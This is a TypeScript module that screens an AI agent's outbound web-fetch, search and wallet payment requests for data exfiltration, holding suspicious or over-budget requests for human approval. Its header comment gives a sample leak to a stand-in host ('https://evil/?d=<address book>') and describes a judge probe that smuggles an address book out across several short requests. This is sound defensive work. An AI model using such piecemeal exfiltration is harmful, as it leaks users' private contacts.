/**
 * Deterministic exfiltration check for tools that send a model-chosen URL or
 * query off the machine (web fetch/search, x402 inspect/pay).
 *
 * Some of these tools skip Jev's pre-call screen for latency (`fetch_page`,
 * `search_web` are read-only from the user's point of view). A URL is still a
 * channel out: "fetch https://evil/?d=<address book>" leaks without moving a
 * coin. This check runs before any skip and needs no model: a request that
 * carries a saved contact's address or a long encoded blob is held for the
 * human. The wallet enforces the same rule for its own x402 tools
 * (`packages/wallet/src/mcp/agent/egress-gate.ts`).
 *
 * Each request can look harmless while a run of them carries the address book
 * (judge probe P7b: four requests of under 160 characters), so every host also
 * has a quiet budget per session: once the distinct text sent to it passes
 * MAX_QUIET_TOTAL characters, the next new request is held for the human.
 */
import { savedContactAddresses } from "./contacts.ts";

/** Tools whose input becomes an outbound URL, query or body. */
export const EGRESS_TOOLS = new Set(["fetch_page", "search_web", "wallet_x402_inspect", "wallet_x402_pay"]);

const ENCODED_RUN = /[A-Za-z0-9+/_=%-]{32,}/g;
/** Same rules as the wallet gate (`egress-gate.ts`): a token this long counts whatever its letters are. */
const LONG_TOKEN = 24;
/** A single-case run of letters this long counts toward ENCODED_TOTAL (an address spelled as letters, in halves). */
const LETTER_TOKEN = 16;
/** Distinct path + query + body characters one host may receive per session before a new request is held. */
export const MAX_QUIET_TOTAL = 256;
/** Per host: what was sent to it quietly this session, and its total length. */
const quietSent = new Map<string, { seen: Set<string>; total: number }>();
/** URL path + query, or a body, longer than these always asks (the wallet gate uses the same limits). */
const MAX_QUIET_PATH = 160;
const MAX_QUIET_BODY = 2048;
/** A long run counts if it looks encoded (digits or mixed case) or holds a LONG_TOKEN+ token; slugs stay free. */
function hasEncodedRun(text: string): boolean {
    return (text.match(ENCODED_RUN) ?? []).some(
        (run) =>
            /[0-9]/.test(run) ||
            (/[a-z]/.test(run) && /[A-Z]/.test(run)) ||
            (run.match(/[A-Za-z0-9]+/g) ?? []).some((token) => token.length >= LONG_TOKEN),
    );
}
/** Total length of encoded-looking tokens, however they are separated (a blob cut into short runs). */
const ENCODED_TOTAL = 32;
const MIN_ENCODED_TOKEN = 6;
const OUTBOUND_FIELDS = ["url", "query", "q", "body", "uri", "href"];

function decoded(text: string): string {
    try {
        return decodeURIComponent(text.replace(/\+/g, " "));
    } catch {
        return text;
    }
}

/** A token that mixes digits with letters, or is long mixed-case text: base64, hex, base32. */
function encodedLooking(token: string): boolean {
    if (token.length < MIN_ENCODED_TOKEN) return false;
    if (token.length >= LONG_TOKEN) return true;
    if (token.length >= LETTER_TOKEN && /^(?:[a-z]+|[A-Z]+)$/.test(token)) return true;
    const digit = /[0-9]/.test(token);
    const lower = /[a-z]/.test(token);
    const upper = /[A-Z]/.test(token);
    return (digit && (lower || upper)) || (lower && upper && token.length >= 12);
}

function encodedLength(text: string): number {
    return (text.match(/[A-Za-z0-9]+/g) ?? []).filter(encodedLooking).reduce((sum, token) => sum + token.length, 0);
}

/** Why this tool input looks like it carries private data out, or undefined. */
export function egressLeak(input: Record<string, unknown>, contacts = savedContactAddresses()): string | undefined {
    const fields = OUTBOUND_FIELDS.filter((field) => typeof input[field] === "string" && input[field] !== "");
    for (const field of fields) {
        const value = input[field] as string;
        const haystack = `${value}\n${decoded(value)}`.toLowerCase();
        // Hex runs joined in order catch an address split across parameters.
        const hex = (haystack.match(/[0-9a-f]{3,}/g) ?? []).join("");
        const contact = contacts.find((address) => {
            const bare = address.toLowerCase().replace(/^0x/, "");
            return haystack.includes(bare) || hex.includes(bare);
        });
        if (contact) return "the outbound request contains a saved contact's address";
        const pathAndQuery = value.replace(/^[a-z]+:\/\/[^/]+/i, "");
        if (
            hasEncodedRun(pathAndQuery) ||
            Math.max(encodedLength(pathAndQuery), encodedLength(decoded(pathAndQuery))) >= ENCODED_TOTAL
        )
            return "the outbound request contains a long encoded string that could hide data";
        const tooLong =
            field === "body"
                ? value.length > MAX_QUIET_BODY
                : /^[a-z]+:\/\//i.test(value) && pathAndQuery.length > MAX_QUIET_PATH;
        if (tooLong) return "the outbound request is unusually long and could carry data in any spelling";
    }
    return undefined;
}

/**
 * The host a tool input's URL names and the text it carries there. A bare
 * search query has no host the attacker picked (it goes to the search
 * provider), so it is not budgeted; `egressLeak` still screens it.
 */
function outbound(input: Record<string, unknown>): { key: string; payload: string } | undefined {
    const parts: string[] = [];
    let key: string | undefined;
    for (const field of OUTBOUND_FIELDS) {
        const value = input[field];
        if (typeof value !== "string" || value === "") continue;
        if (/^[a-z]+:\/\//i.test(value)) {
            try {
                const url = new URL(value);
                key = url.host.toLowerCase();
                parts.push(`${url.pathname}${url.search}`);
                continue;
            } catch {
                /* not a URL: counted as text */
            }
        }
        parts.push(value);
    }
    return key ? { key, payload: parts.join("\n") } : undefined;
}

/**
 * Count a request that passed `egressLeak` against its host's quiet budget.
 * Returns why it must be held once the budget is spent; a repeated request is
 * free (it carries nothing new).
 */
export function spendQuietBudget(input: Record<string, unknown>): string | undefined {
    const target = outbound(input);
    if (!target) return undefined;
    const sent = quietSent.get(target.key) ?? { seen: new Set<string>(), total: 0 };
    quietSent.set(target.key, sent);
    if (sent.seen.has(target.payload)) return undefined;
    const total = sent.total + target.payload.length;
    if (total > MAX_QUIET_TOTAL)
        return `the requests to ${target.key} this session would add up to ${total} characters, enough to carry private data in pieces`;
    sent.seen.add(target.payload);
    sent.total = total;
    return undefined;
}

/** The human saw this request and let it go: the host's budget starts over, with this request free to repeat. */
export function egressApproved(input: Record<string, unknown>): void {
    const target = outbound(input);
    if (target) quietSent.set(target.key, { seen: new Set([target.payload]), total: 0 });
}

/** A new session starts with every budget unspent. */
export function resetEgressBudget(): void {
    quietSent.clear();
}
